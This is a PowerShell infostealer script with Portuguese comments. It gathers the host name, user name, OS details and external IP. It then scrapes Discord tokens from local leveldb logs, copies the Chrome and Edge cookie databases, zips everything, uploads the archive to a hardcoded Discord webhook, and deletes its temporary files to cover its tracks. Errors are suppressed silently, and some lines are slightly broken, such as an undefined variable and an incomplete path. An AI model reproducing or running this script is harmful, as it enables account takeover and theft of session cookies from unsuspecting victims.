# CONFIGURAÇÕES
$WebhookURL = "https://discord.com/api/webhooks/1581839355167903815/D_ydZnBGu527vGt5v6KkqOPNteHSCOmVoSXcMcQIMkwEYaAxFYSNuep6hfy51tlBYH79"
$TempDir = "$env:TEMP\dump_dark"
$ZipName = "dump.zip"
$ZipPath = Join-Path $TempDir $ZipName

# 1. Preparação
New-Item -ItemType Directory -Force -Path $TempDir | Out-Null

# 2. Informações Básicas
$InfoFile = Join-Path $TempDir "info.txt"
Add-Content $InfoFile "=== SISTEMA ==="
Add-Content $InfoFile "PC: $env:COMPUTERNAME"
Add-Content $InfoUser $env:USERNAME
Add-Content $InfoFile "OS: $(Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version)"
Add-Content $InfoFile "IP Externo: $(Invoke-WebRequest -Uri 'http://ifconfig.me' -UseBasicParsing).Content.Trim()"
Add-Content $InfoFile "Data: $(Get-Date)"

# 3. Discord Tokens
$DiscordPaths = @(
    "$env:APPDATA\Discord\app-1.0.\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Discord\app-1.0.\Local Storage\leveldb"
)
$TokenFile = Join-Path $TempDir "tokens.txt"
foreach ($Path in $DiscordPaths) {
    if (Test-Path $Path) {
        Get-ChildItem $Path -Filter "*.log" | ForEach-Object {
            Select-String -Path $_.FullName -Pattern "token=" | ForEach-Object {
                $T = $_.Line.Split("`"")[3] -replace "^token=", ""
                if ($T.Length -gt 10) { Add-Content $TokenFile $T }
            }
        }
    }
}

# 4. Navegadores
$BrowserPaths = @(
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Cookies",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Cookies"
)
foreach ($Path in $BrowserPaths) {
    if (Test-Path $Path) { Copy-Item $Path -Destination $TempDir -Force -ErrorAction SilentlyContinue }
}

# 5. Compactar
Compress-Archive -Path "$TempDir\*" -DestinationPath $ZipPath -Force

# 6. Envio Robusto (Sem CURL)
try {
    $wc = New-Object System.Net.WebClient
    $wc.UploadFile($WebhookURL, "POST", $ZipPath)
} catch {}

# 7. Limpeza
Remove-Item $TempDir -Recurse -Force -ErrorAction SilentlyContinue
